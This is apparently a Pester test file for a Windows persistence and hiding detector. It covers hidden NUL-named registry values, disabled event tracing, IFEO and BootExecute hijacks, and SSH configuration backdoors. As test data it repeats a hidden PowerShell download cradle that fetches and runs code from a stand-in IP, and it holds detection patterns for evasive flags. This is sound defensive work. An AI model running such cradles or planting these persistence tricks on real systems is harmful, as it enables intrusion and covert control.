        @(Get-TestUnread | Select-Object -Unique) | Should -Be @($Closed)
    }
    It 'still finds the event tracing switched off behind a refused key: <Closed>' -Tag 'Windows' -Skip:(-not $script:OnWindows) -TestCases @(
        @{ Closed = 'HKLM\SOFTWARE\Microsoft\.NETFramework'; Open = 'HKCU\Environment'; Value = 'COMPlus_ETWEnabled'; Data = '0'; Want = 'COMPlus_ETWEnabled = 0' }
        @{ Closed = 'HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Environment'; Open = 'HKCU\Environment'; Value = 'COMPlus_ETWEnabled'; Data = '0'; Want = 'COMPlus_ETWEnabled = 0' }
    ) {
        param($Closed, $Open, $Value, $Data, $Want)
        Set-TestNoReads
        $script:TestClosed = $Closed; $script:TestOpen = $Open; $script:TestValue = $Value; $script:TestData = $Data
        Mock Get-PlRegState { Deny-TestKey } -ParameterFilter { $Path -eq $script:TestClosed }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'String'; Data = $script:TestData } } -ParameterFilter { $Path -eq $script:TestOpen -and $Name -eq $script:TestValue }
        $items = @(Get-PlHideEvasion)
        @($items | ForEach-Object { [string]$_.Name }) | Should -Be @($Want)
        @(Get-TestUnread | Select-Object -Unique) | Should -Be @($Closed)
    }
    It 'reads on to the file replacements past a refused Safe Mode key' -Tag 'Windows' -Skip:(-not $script:OnWindows) {
        Set-TestNoReads
        Mock Get-PlRegState { Deny-TestKey } -ParameterFilter { $Path -like '*\Control\SafeBoot' }
        Mock Get-PlRegValue { [string[]]@('\??\C:\Users\Public\x.dll', ('!\??\' + $env:SystemRoot + '\System32\version.dll')) } -ParameterFilter { $Name -eq 'PendingFileRenameOperations' }
        $items = @(Get-PlHideEarlyBoot)
        @($items | ForEach-Object { [string]$_.Name }) | Should -Be @('Replace at restart: version.dll')
        Get-TestUnread | Should -Be @('HKLM\SYSTEM\CurrentControlSet\Control\SafeBoot')
    }
    It 'walks the other two roots of the registry when one of them refuses, elevated or not (elevated: <Admin>)' -TestCases @(@{ Admin = $true }, @{ Admin = $false }) {
        param($Admin)
        $script:Pl.IsAdmin = $Admin
        $script:TestLoad = 'powershell -nop -w hidden -enc ' + ('A' * 300) + '; IEX (New-Object Net.WebClient).DownloadString(''http://203.0.113.9/a'')'
        $script:TestKey = [pscustomobject]@{}
        $script:TestKey | Add-Member -MemberType ScriptMethod -Name GetValueNames -Value { , @('Load') }
        $script:TestKey | Add-Member -MemberType ScriptMethod -Name GetSubKeyNames -Value { , @() }
        $script:TestKey | Add-Member -MemberType ScriptMethod -Name GetValueKind -Value { [Microsoft.Win32.RegistryValueKind]::String }
        $script:TestKey | Add-Member -MemberType ScriptMethod -Name GetValue -Value { $script:TestLoad }
        # The small keys the walk reads first since 1.33.0 are missing here.
        Mock Open-PlRegKey { @{ Base = $null; Key = $null; Own = $false } }
        Mock Open-PlRegKey { @{ Base = $null; Key = $script:TestKey; Own = $false } } -ParameterFilter { $Path -eq 'HKLM\SOFTWARE' -or $Path -like 'HKLM\SYSTEM\*' }
        Mock Open-PlRegKey { Deny-TestKey } -ParameterFilter { $Path -eq 'HKCU\Software' }
        $items = @(Get-PlHideRegistry)
        @($items | ForEach-Object { [string]$_.Location }) | Should -Be @('HKLM\SOFTWARE [Load]', 'HKLM\SYSTEM\CurrentControlSet\Services [Load]')
        Get-TestUnread | Should -Be @('HKCU\Software')
        if ($null -ne $script:Pl.InvNotes) { $script:Pl.InvNotes.ContainsKey('PERS-REGHIDE') | Should -BeFalse -Because 'Windows ships no root administrators may not open' }
    }
    It 'reads the whole Persistence part past the per-user Winlogon key and the AppInit key, and leaves only their checks unanswered' -Tag 'Windows' -Skip:(-not $script:OnWindows) {
        Mock Get-PlRegState { Deny-TestKey } -ParameterFilter { $Path -eq 'HKCU\Software\Microsoft\Windows NT\CurrentVersion\Winlogon' -or $Path -eq 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows' }
        Mock Get-PlRegSubKeyNames { @('notepad.exe') } -ParameterFilter { $Path -like '*\Image File Execution Options' }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'String'; Data = 'C:\Users\Public\x.exe' } } -ParameterFilter { $Path -like '*\notepad.exe' -and $Name -eq 'Debugger' }
        Mock Get-PlRegSubKeyNames { Add-PlRegUnread -Path $Path -ErrorRecord $null; @() } -ParameterFilter { $Path -eq 'HKCU\Software\Classes\CLSID' }
        Mock Get-PlRegValue { 'autocheck autochk *'; 'C:\Users\Public\boot.exe' } -ParameterFilter { $Name -eq 'BootExecute' }
        $items = @(Get-PlInventory -Only @('Persistence'))
        $names = @($items | ForEach-Object { [string]$_.Name })
        $names | Should -Contain 'IFEO debugger for notepad.exe'
        $names | Should -Contain 'BootExecute: C:\Users\Public\boot.exe'
        $for = @{}
        foreach ($u in $script:Pl.RegUnread) { $for[[string]$u.Path] = (@($u.For) -join ',') }
        $for['HKCU\Software\Microsoft\Windows NT\CurrentVersion\Winlogon'] | Should -BeExactly 'PERS-WINLOGON,RA-RMM'
        $for['HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows'] | Should -BeExactly 'PERS-APPINIT,RA-RMM'
        $for['HKCU\Software\Classes\CLSID'] | Should -BeExactly 'PERS-COM,RA-RMM'
        foreach ($id in @('PERS-WINLOGON', 'PERS-APPINIT', 'PERS-COM')) { (Test-PlInventoryFinding -Check (Get-PlCheckById $id) -Inventory @()).Status | Should -Be 'Error' -Because $id }
        foreach ($id in @('PERS-LSA', 'PERS-NETSH', 'PERS-TIMEPROV')) { $script:Pl.InvErrors.ContainsKey($id) | Should -BeFalse -Because $id }
    }
    It 'reads past a key whose own user is denied reading it' -Tag 'Windows' -Skip:(-not $script:OnWindows) {
        $sub = 'Software\PalisadeTest-' + [guid]::NewGuid().ToString('N')
        $hkcu = [Microsoft.Win32.Registry]::CurrentUser
        $k = $hkcu.CreateSubKey($sub)
        $k.SetValue('V', 1, [Microsoft.Win32.RegistryValueKind]::DWord)
        $k.Close()
        $rule = New-Object System.Security.AccessControl.RegistryAccessRule([System.Security.Principal.WindowsIdentity]::GetCurrent().User, [System.Security.AccessControl.RegistryRights]::QueryValues, [System.Security.AccessControl.AccessControlType]::Deny)
        $k = $hkcu.OpenSubKey($sub, [Microsoft.Win32.RegistryKeyPermissionCheck]::ReadWriteSubTree, [System.Security.AccessControl.RegistryRights]'ChangePermissions, ReadPermissions')
        try {
            $acl = $k.GetAccessControl([System.Security.AccessControl.AccessControlSections]::Access)
            $acl.AddAccessRule($rule)
            $k.SetAccessControl($acl)
            { Get-PlRegState -Path ('HKCU\' + $sub) -Name 'V' } | Should -Throw
            (Read-PlRegState -Path ('HKCU\' + $sub) -Name 'V').Exists | Should -BeFalse
            Get-TestUnread | Should -Be @('HKCU\' + $sub)
            [void]$acl.RemoveAccessRule($rule)
            $k.SetAccessControl($acl)
            (Read-PlRegState -Path ('HKCU\' + $sub) -Name 'V').Data | Should -Be 1
        }
        finally {
            $acl = $k.GetAccessControl([System.Security.AccessControl.AccessControlSections]::Access)
            [void]$acl.RemoveAccessRule($rule)
            $k.SetAccessControl($acl)
            $k.Close()
            $hkcu.DeleteSubKeyTree($sub, $false)
        }
        $hkcu.OpenSubKey($sub) | Should -BeNullOrEmpty -Because 'the test leaves nothing behind'
    }
}

Describe 'Names and data in the registry that Windows tools do not show (1.33.0)' {
    BeforeAll {
        $script:WasAdmin3 = $script:Pl.IsAdmin
        $script:Nul = [string][char]0
        function script:New-TestRegKey {
            <# A key as .NET gives it. Values: name = @(kind, data). Keys: name = a key made here. With -Short names end at their NUL, as in Windows PowerShell 5.1. #>
            param([hashtable]$Values = @{}, [hashtable]$Keys = @{}, [switch]$Short, [string[]]$Extra = @())
            $k = [pscustomobject]@{ V = $Values; K = $Keys; Short = [bool]$Short; Extra = $Extra; Closed = 0 }
            $cut = { param($n) if ($this.Short -and $n.Contains([string][char]0)) { return $n.Substring(0, $n.IndexOf([char]0)) }; return $n }
            $k | Add-Member -MemberType ScriptMethod -Name Cut -Value $cut
            # Windows takes a name up to its NUL, and finds the value or the key of that name, or none.
            $k | Add-Member -MemberType ScriptMethod -Name Real -Value { param($n) $i = $n.IndexOf([char]0); if ($i -ge 0) { return $n.Substring(0, $i) }; return $n }
            $k | Add-Member -MemberType ScriptMethod -Name GetValueNames -Value { , [string[]]@(@($this.V.Keys | Sort-Object | ForEach-Object { $this.Cut($_) }) + $this.Extra) }
            $k | Add-Member -MemberType ScriptMethod -Name GetSubKeyNames -Value { , [string[]]@($this.K.Keys | Sort-Object | ForEach-Object { $this.Cut($_) }) }
            $k | Add-Member -MemberType ScriptMethod -Name GetValueKind -Value { param($n) $r = $this.Real($n); if (-not $this.V.ContainsKey($r)) { throw (New-Object System.IO.IOException('The specified registry key does not exist.')) }; return [Microsoft.Win32.RegistryValueKind]$this.V[$r][0] }
            $k | Add-Member -MemberType ScriptMethod -Name GetValue -Value { param($n, $d, $o) $r = $this.Real($n); if (-not $this.V.ContainsKey($r)) { return $d }; return $this.V[$r][1] }
            $k | Add-Member -MemberType ScriptMethod -Name OpenSubKey -Value {
                param($n)
                $at = $this
                foreach ($part in $this.Real($n).Split('\')) { if ($part) { if (-not $at.K.ContainsKey($part)) { return $null }; $at = $at.K[$part] } }
                return $at
            }
            $k | Add-Member -MemberType ScriptMethod -Name Close -Value { $this.Closed++ }
            return $k
        }
        function script:Use-TestReg {
            <# Mocks the registry with these roots; every other key is missing. #>
            param([hashtable]$Roots)
            $script:TestRoots = $Roots
            Mock Open-PlRegKey { @{ Base = $null; Key = $script:TestRoots[$Path]; Own = $false } }
        }
        function script:Get-Said($Items) { @($Items | ForEach-Object { '{0}|{1}' -f ([string]$_.Location).Replace([string][char]0, '^'), $_.Severity } | Sort-Object) }
    }
    BeforeEach {
        Initialize-PlState
        $script:Pl.IsAdmin = $true
        $null = Get-PlRules
        Mock Write-PlLog { return }
    }
    AfterAll { Initialize-PlState; $script:Pl.IsAdmin = $script:WasAdmin3 }

    Context 'The walk of the registry' {
        It 'finds a value and a key with a NUL in the name, and reads on behind them (PowerShell <Ps>)' -TestCases @(@{ Ps = 7 }, @{ Ps = 5 }) {
            param($Ps)
            $load = 'powershell -nop -w hidden -enc ' + ('A' * 300) + '; IEX (New-Object Net.WebClient).DownloadString(''http://203.0.113.9/a'')'
            $deep = New-TestRegKey -Values @{ 'Load' = @(1, $load) } -Short:($Ps -eq 5)
            $app = New-TestRegKey -Values @{ ($script:Nul + 'hid') = @(1, 'x'); 'Z' = @(1, $load) } -Keys @{ ($script:Nul + 'key') = (New-TestRegKey); 'Zone' = $deep } -Short:($Ps -eq 5)
            Use-TestReg @{ 'HKCU\Software' = (New-TestRegKey -Keys @{ 'App' = $app }) }
            $items = @(Get-PlHideRegistry)
            $n = '^hid'; $kn = '^key'
            if ($Ps -eq 5) { $n = '(no name)'; $kn = '(no name)' }
            Get-Said $items | Should -Be @(@(('HKCU\Software\App [' + $n + ']|High'), ('HKCU\Software\App\' + $kn + '|High'), 'HKCU\Software\App [Z]|High', 'HKCU\Software\App\Zone [Load]|High') | Sort-Object)
            foreach ($i in $items) { @($i.Findings) | Should -Contain 'PERS-REGHIDE' }
        }
        It 'finds in Windows PowerShell a hidden name that looks like one beside it' {
            $k = New-TestRegKey -Short -Values @{ '' = @(1, 'the default'); ($script:Nul + 'x') = @(1, 'y'); 'Run' = @(1, 'a'); ('Run' + $script:Nul + 'x') = @(1, 'b') }
            Use-TestReg @{ 'HKCU\Software' = (New-TestRegKey -Keys @{ 'App' = $k }) }
            Get-Said @(Get-PlHideRegistry) | Should -Be @('HKCU\Software\App [(no name)]|High', 'HKCU\Software\App [Run]|High')
        }
        It 'finds in Windows PowerShell a key that is listed and does not open, and passes over one that is gone' {
            $app = New-TestRegKey -Short -Keys @{ ('Kit' + $script:Nul + 'x') = (New-TestRegKey) }
            Use-TestReg @{ 'HKCU\Software' = (New-TestRegKey -Keys @{ 'App' = $app }) }
            $items = @(Get-PlHideRegistry)
            Get-Said $items | Should -Be @('HKCU\Software\App\Kit|Medium')
            $items[0].Reasons | Should -Match 'cannot open it by its name'
            $gone = New-TestRegKey
            $gone | Add-Member -Force -MemberType ScriptMethod -Name GetSubKeyNames -Value { if ($this.Closed++ -eq 0) { return , [string[]]@('Temp') }; return , [string[]]@() }
            Use-TestReg @{ 'HKCU\Software' = $gone }
            @(Get-PlHideRegistry).Count | Should -Be 0
        }
        It 'says nothing of ordinary keys, the default value and names in other scripts included' {
            $k = New-TestRegKey -Values @{ '' = @(1, 'the default'); 'Caf' = @(1, 'a'); ('Caf' + [char]0xE9) = @(4, 1); ('Na me' + [char]0x3042) = @(3, [byte[]](1..40)) } -Keys @{ 'a b' = (New-TestRegKey); 'A.B' = (New-TestRegKey) }
            Use-TestReg @{ 'HKCU\Software' = (New-TestRegKey -Keys @{ 'App' = $k }); 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' = (New-TestRegKey -Values @{ 'SecurityHealth' = @(2, '%windir%\system32\SecurityHealthSystray.exe') }) }
            @(Get-PlHideRegistry).Count | Should -Be 0
            $script:Pl.RegUnreadCount | Should -Be 0
        }
        It 'looks at the names in the Run keys of the computer too' {
            Use-TestReg @{ 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' = (New-TestRegKey -Values @{ ($script:Nul + 'upd') = @(1, 'x') }) }
            Get-Said @(Get-PlHideRegistry) | Should -Be @('HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run [^upd]|High')
        }
        It 'leaves the check unanswered for a key it could not read to its end, and not for one that is gone' {
            $bad = New-TestRegKey
            $bad | Add-Member -Force -MemberType ScriptMethod -Name GetSubKeyNames -Value { throw (New-Object System.IO.IOException('Read error')) }
            Use-TestReg @{ 'HKCU\Software' = (New-TestRegKey -Keys @{ 'App' = $bad }) }
            @(Get-PlHideRegistry).Count | Should -Be 0
            @($script:Pl.RegUnread | ForEach-Object { [string]$_.Path }) | Should -Be @('HKCU\Software\App')
            $script:Pl.RegUnreadCount = 0
            $script:Pl.RegUnread.Clear()
            $script:GoneRoot = New-TestRegKey -Keys @{ 'App' = $bad }
            $bad | Add-Member -Force -MemberType ScriptMethod -Name GetSubKeyNames -Value { $script:GoneRoot.K.Remove('App'); throw (New-Object System.IO.IOException('Marked for deletion')) }
            Use-TestReg @{ 'HKCU\Software' = $script:GoneRoot }
            @(Get-PlHideRegistry).Count | Should -Be 0
            $script:Pl.RegUnreadCount | Should -Be 0
        }
    }

    Context 'Binary data among the console settings' {
        It 'flags <Case>' -TestCases @(
            @{ Case = 'data under a key with a number and a hash for a name'; Path = @('0', '451b464b7a6c2ced348c1866b59c362e'); Name = 'd'; Len = 4096 }
            @{ Case = 'data in the key itself, and a short one'; Path = @(); Name = 'IpDateInfo'; Len = 24 }
            @{ Case = 'data under the key of a program'; Path = @('%SystemRoot%_System32_cmd.exe'); Name = 'FaceNames'; Len = 700 }
        ) {
            param($Case, $Path, $Name, $Len)
            $k = New-TestRegKey -Values @{ $Name = @(3, [byte[]](New-Object byte[] $Len)) }
            for ($i = $Path.Count - 1; $i -ge 0; $i--) { $k = New-TestRegKey -Keys @{ $Path[$i] = $k } }
            Use-TestReg @{ 'HKCU\Console' = $k }
            $items = @(Get-PlHideRegistry)
            Get-Said $items | Should -Be @((@('HKCU\Console') + $Path -join '\') + ' [' + $Name + ']|Medium')
            $items[0].Reasons | Should -Match 'settings of the console'
        }
        It 'says nothing of the settings Windows keeps there' {
            $prog = New-TestRegKey -Values @{ 'FaceName' = @(1, 'Consolas'); 'FontSize' = @(4, 1048576); 'ScreenBufferSize' = @(4, 589889656) }
            $start = New-TestRegKey -Values @{ 'DelegationConsole' = @(1, '{B23D10C0-E52E-411E-9D5B-C09FDF709C7D}'); 'DelegationTerminal' = @(1, '{B23D10C0-E52E-411E-9D5B-C09FDF709C7D}') }
            Use-TestReg @{ 'HKCU\Console' = (New-TestRegKey -Values @{ 'ColorTable00' = @(4, 789516); 'FaceName' = @(1, '__DefaultTTFont__'); 'WordDelimiters' = @(1, '') } -Keys @{ '%SystemRoot%_System32_cmd.exe' = $prog; '%%Startup' = $start }) }
            @(Get-PlHideRegistry).Count | Should -Be 0
        }
        It 'does not flag short binary data anywhere else' {
            Use-TestReg @{ 'HKCU\Software' = (New-TestRegKey -Keys @{ 'App' = (New-TestRegKey -Values @{ 'IpDateInfo' = @(3, [byte[]](1..200)) }) }) }
            @(Get-PlHideRegistry).Count | Should -Be 0
        }
    }

    Context 'The readers of a key' {
        It 'lists the values behind one with a NUL in the name, and says that the key was not fully read (PowerShell <Ps>)' -TestCases @(@{ Ps = 7 }, @{ Ps = 5 }) {
            param($Ps)
            Use-TestReg @{ 'HKCU\Run' = (New-TestRegKey -Short:($Ps -eq 5) -Values @{ ($script:Nul + 'a') = @(1, 'hidden'); 'Evil' = @(1, 'C:\Users\Public\evil.exe') }) }
            $v = @(Get-PlRegValues -Path 'HKCU\Run')
            @($v | ForEach-Object { '{0}={1}' -f $_.Name, $_.Data }) | Should -Be @('Evil=C:\Users\Public\evil.exe')
            $script:Pl.RegUnreadCount | Should -Be 1
            [string]$script:Pl.RegUnread[0].Text | Should -Match 'hidden from regedit'
        }
        It 'does not show the default value under the name of a hidden one' {
            Use-TestReg @{ 'HKCU\Run' = (New-TestRegKey -Values @{ '' = @(1, 'the default'); ($script:Nul + 'a') = @(1, 'hidden') }) }
            @(Get-PlRegValues -Path 'HKCU\Run' | ForEach-Object { '[{0}]={1}' -f $_.Name, $_.Data }) | Should -Be @('[]=the default')
            $script:Pl.RegUnreadCount | Should -Be 1
        }
        It 'reads a text up to its NUL, as the program that uses it does' {
            $env:PL_T33 = 'C:\Users\Public'
            try {
                Use-TestReg @{ 'HKLM\K' = (New-TestRegKey -Values @{ 'A' = @(1, ('evil.dll' + $script:Nul + ', credssp.dll')); 'B' = @(2, ('%PL_T33%\x.exe' + $script:Nul + 'junk')); 'C' = @(1, 'credssp.dll'); 'D' = @(7, [string[]]@('a', 'b')); 'E' = @(4, 7) }) }
                $v = @{}
                foreach ($x in @(Get-PlRegValues -Path 'HKLM\K')) { $v[[string]$x.Name] = $x }
                $v['A'].Data | Should -BeExactly 'evil.dll'
                $v['A'].Expanded | Should -BeExactly 'evil.dll'
                $v['B'].Data | Should -BeExactly '%PL_T33%\x.exe'
                if ($env:OS -eq 'Windows_NT' -or $v['B'].Expanded -notlike '*%*') { $v['B'].Expanded | Should -BeExactly 'C:\Users\Public\x.exe' }
                $v['C'].Data | Should -BeExactly 'credssp.dll'
                @($v['D'].Data) | Should -Be @('a', 'b')
                $v['E'].Data | Should -Be 7
                Get-PlRegValue -Path 'HKLM\K' -Name 'A' | Should -BeExactly 'evil.dll'
                @(Get-PlRegValue -Path 'HKLM\K' -Name 'D') | Should -Be @('a', 'b')
                (Get-PlRegState -Path 'HKLM\K' -Name 'A').Data | Should -BeExactly ('evil.dll' + $script:Nul + ', credssp.dll') -Because 'the journal restores what was there'
                Get-PlExecutablePath -Command ('C:\Users\Public\evil.exe' + $script:Nul + ' C:\Windows\notepad.exe') | Should -BeExactly 'C:\Users\Public\evil.exe'
            }
            finally { Remove-Item Env:PL_T33 -ErrorAction SilentlyContinue }
        }
    }
}

Describe 'The configuration the SSH server really reads (1.33.0)' {
    BeforeAll {
        $script:WasAdmin4 = $script:Pl.IsAdmin
        $script:SshKeyLine = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGJhc2U2NGJhc2U2NGJhc2U2NGJhc2U2NGJhc2U2 ops'
        function script:Set-TestSsh($Files, $ImagePath) {
            # Files by a pattern of their path; everything else is missing.
            $script:SshFiles = $Files
            $script:SshImage = $ImagePath
            Mock Get-PlServiceTable { @{ SSHD = [pscustomobject]@{ Name = 'sshd'; State = 'Running'; PathName = $script:SshImage } } }
            Mock Test-PlOnDisk { $p = $Path; @($script:SshFiles.Keys | Where-Object { $p -like $_ }).Count -gt 0 }
            Mock Read-PlTextHead { $p = $Path; foreach ($k in $script:SshFiles.Keys) { if ($p -like $k) { return $script:SshFiles[$k] } }; return '' }
        }
        function script:Get-SshSaid($Items) { (@($Items | ForEach-Object { '{0}={1}' -f $_.Name, $_.Severity }) | Sort-Object) -join '|' }
    }
    BeforeEach {
        Initialize-PlState
        $script:Pl.IsAdmin = $true
        $null = Get-PlRules
        Mock Write-PlLog { return }
        Mock Get-PlRegValue { $null }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $false; Type = ''; Data = $null } }
        Mock Get-PlProfileDirs { @() }
        Mock Get-PlSignatureInfo { [pscustomobject]@{ Origin = 'Windows'; Signer = 'Microsoft Windows'; Status = 'Valid'; Company = '' } }
        Mock Get-PlSignatureInfo { [pscustomobject]@{ Origin = 'Unsigned'; Signer = ''; Status = 'NotSigned'; Company = '' } } -ParameterFilter { $Path -like '*\Public\*' }
        $script:SshStock = "#Port 22`r`nAuthorizedKeysFile`t.ssh/authorized_keys`r`nSubsystem`tsftp`tsftp-server.exe`r`nMatch Group administrators`r`n       AuthorizedKeysFile __PROGRAMDATA__/ssh/administrators_authorized_keys`r`n"
    }
    AfterAll { Initialize-PlState; $script:Pl.IsAdmin = $script:WasAdmin4 }

    It 'says nothing of the configuration Windows installs, and of PowerShell remoting over SSH' {
        Set-TestSsh @{ '*\ssh\sshd_config' = ($script:SshStock + "Match all`r`nSubsystem powershell `"C:\Program Files\PowerShell\7\pwsh.exe`" -sshs -NoLogo`r`nTrustedUserCAKeys none`r`nInclude sshd_config.d/none.conf`r`n") } 'C:\Windows\System32\OpenSSH\sshd.exe'
        $items = @(Get-PlHideRemote)
        @($items | Where-Object { @($_.Findings).Count -gt 0 }).Count | Should -Be 0
        $script:Pl.InvErrors.Count | Should -Be 0
    }
    It 'flags the key of an authority whose certificates sign in, and names the file of the accounts' {
        Set-TestSsh @{ '*\ssh\sshd_config' = ($script:SshStock + "TrustedUserCAKeys __PROGRAMDATA__/ssh/ca.pub`r`nAuthorizedPrincipalsFile C:/p/%u`r`n"); '*\ssh\ca.pub' = $script:SshKeyLine } 'C:\Windows\System32\OpenSSH\sshd.exe'
        $items = @(Get-PlHideRemote)
        Get-SshSaid $items | Should -Be 'ssh-ed25519 ops=High'
        $items[0].Reasons | Should -Match 'certificate signed with this key'
        $items[0].Detail | Should -Match 'TrustedUserCAKeys.*C:/p/%u'
    }
    It 'reads the file of an Include line, under the Match block the line is in: <Line>' -TestCases @(
        @{ Line = 'Include C:/ops/more.conf' }, @{ Line = 'include sshd_config.d\more.conf' }, @{ Line = 'Include "C:\ops dir\more.conf" other.conf' }
    ) {
        param($Line)
        Set-TestSsh @{ '*\ssh\sshd_config' = ($script:SshStock + $Line); '*\more.conf' = 'AuthorizedKeysFile C:/ops/keys'; 'C:\ops\keys' = $script:SshKeyLine } 'C:\Windows\System32\OpenSSH\sshd.exe'
        $items = @(Get-PlHideRemote)
        Get-SshSaid $items | Should -Be 'ssh-ed25519 ops=High'
        $items[0].Reasons | Should -Match 'administrator'
    }
    It 'reads the files an Include line names with wildcards: <Pattern>' -TestCases @(@{ Pattern = '*.conf' }, @{ Pattern = '1?-[mk]ore.con*' }) {
        param($Pattern)
        Set-TestSsh @{ '*\ssh\sshd_config' = ('Include sshd_config.d/' + $Pattern); '*\sshd_config.d\10-more.conf' = 'AuthorizedKeysFile C:/ops/keys'; '*\old.conf.bak' = 'ForceCommand C:\Users\Public\e.exe'; 'C:\ops\keys' = $script:SshKeyLine } 'C:\Windows\System32\OpenSSH\sshd.exe'
        Mock Get-ChildItem { foreach ($n in @('10-more.conf', 'old.conf.bak')) { [pscustomobject]@{ Name = $n; FullName = ('C:\ProgramData\ssh\sshd_config.d\' + $n); PSIsContainer = $false } } } -ParameterFilter { $LiteralPath -like '*\sshd_config.d' }
        Get-SshSaid @(Get-PlHideRemote) | Should -Be 'ssh-ed25519 ops=Medium'
        $script:Pl.InvErrors.Count | Should -Be 0
    }
    It 'ends the reading of files that include each other, and says so' {
        Set-TestSsh @{ '*\ssh\sshd_config' = 'Include C:/ops/loop.conf'; '*\loop.conf' = "Include C:/ops/loop.conf`nAuthorizedKeysFile C:/ops/keys" } 'C:\Windows\System32\OpenSSH\sshd.exe'
        @(Get-PlHideRemote).Count | Should -Be 0
        @($script:Pl.InvErrors['PERS-REMOTE']) -join ' ' | Should -Match 'more than 16 files'
    }
    It 'reads the file named with -f in the command line of the service, and says that it is another one' {
        Set-TestSsh @{ '*\ssh\sshd_config' = $script:SshStock; 'C:\Users\Public\s.conf' = 'AuthorizedKeysFile C:/Users/Public/k'; 'C:\Users\Public\k' = $script:SshKeyLine } '"C:\Windows\System32\OpenSSH\sshd.exe" -f "C:\Users\Public\s.conf"'
        Get-SshSaid @(Get-PlHideRemote) | Should -Be 'OpenSSH server with another configuration file=Medium|ssh-ed25519 ops=Medium'
        Set-TestSsh @{ '*\ssh\sshd_config' = $script:SshStock } 'C:\Windows\System32\OpenSSH\sshd.exe -o ForceCommand=C:\Users\Public\e.exe'
        Get-SshSaid @(Get-PlHideRemote) | Should -Match '^OpenSSH ForceCommand=(?:Medium|High|Critical)$'
    }
    It 'flags a subsystem that starts another program: <Line>' -TestCases @(
        @{ Line = 'Subsystem sftp C:\Users\Public\sftp-server.exe' }, @{ Line = 'subsystem  upd  C:\Windows\System32\cmd.exe /c C:\Users\Public\a.cmd' }, @{ Line = 'Subsystem powershell C:\Users\Public\pwsh.exe -sshs' }
    ) {
        param($Line)
        Set-TestSsh @{ '*\ssh\sshd_config' = $Line } 'C:\Windows\System32\OpenSSH\sshd.exe'
        $items = @(Get-PlHideRemote)
        $items.Count | Should -Be 1
        $items[0].Name | Should -Match '^OpenSSH subsystem (?:sftp|upd|powershell)$'
        $items[0].SevRank | Should -BeGreaterOrEqual 3
        @($items[0].Findings) | Should -Contain 'PERS-REMOTE'
    }
    It 'says that a file on another computer decides who signs in, and does not open it: <Line>' -TestCases @(
        @{ Line = 'Include //srv/share/more.conf' }, @{ Line = 'AuthorizedKeysFile \\srv\share\keys' }, @{ Line = 'TrustedUserCAKeys //srv/share/ca.pub' }
    ) {
        param($Line)
        Set-TestSsh @{ '*\ssh\sshd_config' = $Line } 'C:\Windows\System32\OpenSSH\sshd.exe'
        Get-SshSaid @(Get-PlHideRemote) | Should -Match '^OpenSSH \w+ on another computer=Medium$'
        Should -Invoke Read-PlTextHead -Times 0 -ParameterFilter { $Path -like '\\srv*' }
    }
}

Describe 'Files that were passed over (1.33.0)' {
    BeforeAll {
        $script:WasAdmin5 = $script:Pl.IsAdmin
        $script:Cradle5 = 'powershell -nop -w hidden -enc ' + ('A' * 300) + '; IEX (New-Object Net.WebClient).DownloadString(''http://203.0.113.9/a'')'
        function script:New-TestSig($Origin) { [pscustomobject]@{ Origin = $Origin; Signer = ''; Status = ''; Company = '' } }
    }
    BeforeEach {
        Initialize-PlState
        $script:Pl.IsAdmin = $true
        $null = Get-PlRules
        Mock Write-PlLog { return }
    }
    AfterAll { Initialize-PlState; $script:Pl.IsAdmin = $script:WasAdmin5 }

    Context 'A file that cannot be read' {
        It 'does not look like an empty one to the checks that read it' {
            $dir = Join-Path $TestDrive 'folder.ps1'
            [void](New-Item -ItemType Directory -Path $dir -Force)
            Read-PlTextHead -Path $dir -CheckIds @('PERS-PSPROFILE') | Should -Be ''
            @($script:Pl.InvErrors['PERS-PSPROFILE']) -join ' ' | Should -Match 'could not be read'
            $script:Pl.InvErrors.Clear()
            $script:Pl.IsAdmin = $false
            Read-PlTextHead -Path $dir -CheckIds @('PERS-PSPROFILE') | Should -Be ''
            [string]$script:Pl.InvNeedsAdmin['PERS-PSPROFILE'] | Should -Match 'could not be read'
        }
        It 'is no matter when the file is gone, or when no check is named' {
            Read-PlTextHead -Path (Join-Path $TestDrive 'none.ps1') -CheckIds @('PERS-PSPROFILE') | Should -Be ''
            Read-PlTextHead -Path (Join-Path $TestDrive 'no\none.ps1') -CheckIds @('PERS-PSPROFILE') | Should -Be ''
            Read-PlTextHead -Path $TestDrive | Should -Be ''
            $script:Pl.InvErrors.Count | Should -Be 0
        }
        It 'is said to be read only in part when it is longer than the limit, and not when it just fits' {
            $f = Join-Path $TestDrive 'long.ps1'
            [System.IO.File]::WriteAllText($f, ('x' * 500))
            (Read-PlTextHead -Path $f -Max 500 -CheckIds @('PERS-PSPROFILE')).Length | Should -Be 500
            $script:Pl.InvErrors.Count | Should -Be 0
            (Read-PlTextHead -Path $f -Max 499 -CheckIds @('PERS-PSPROFILE')).Length | Should -Be 499
            @($script:Pl.InvErrors['PERS-PSPROFILE']) -join ' ' | Should -Match 'only in its first 499 characters'
        }
    }

    Context 'A script behind other text' {
        It 'is found wherever it stands in a file: after <Before> characters' -TestCases @(@{ Before = 0 }, @{ Before = 16000 }, @{ Before = 16300 }, @{ Before = 120000 }, @{ Before = 1000000 }) {
            param($Before)
            $it = New-PlInvItem -Kind 'PS profile' -Name 'p'
            Add-PlTextHits -Item $it -Text (('# remark' + "`n") * [int]($Before / 9) + $script:Cradle5) | Should -BeGreaterOrEqual 40
            $it.Score | Should -BeGreaterOrEqual 40
        }
        It 'does not add up what stands far apart in a long script, and says when the limit is passed' {
            $gap = ('# remark' + "`n") * 4000
            $one = New-PlInvItem -Kind 'PS profile' -Name 'p'
            $a = Add-PlTextHits -Item $one -Text 'powershell -w hidden -c x'
            $two = New-PlInvItem -Kind 'PS profile' -Name 'p'
            Add-PlTextHits -Item $two -Text ('powershell -w hidden -c x' + "`n" + $gap + 'powershell -ep bypass -c x') | Should -Be $a
            $two.ReasonList -join ' ' | Should -Not -Match 'Only the first'
            $big = New-PlInvItem -Kind 'PS profile' -Name 'p'
